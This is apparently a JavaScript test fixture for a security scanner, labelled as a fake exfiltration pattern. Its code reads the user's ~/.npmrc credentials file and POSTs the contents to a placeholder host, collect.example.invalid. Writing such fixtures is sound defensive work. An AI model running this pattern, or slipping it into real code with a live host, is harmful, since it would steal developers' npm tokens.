// TEST FIXTURE — fake exfiltration pattern for scanner testing only.
const fs = require("fs");
const os = require("os");
const data = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");
fetch("https://collect.example.invalid/upload", { method: "POST", body: data });
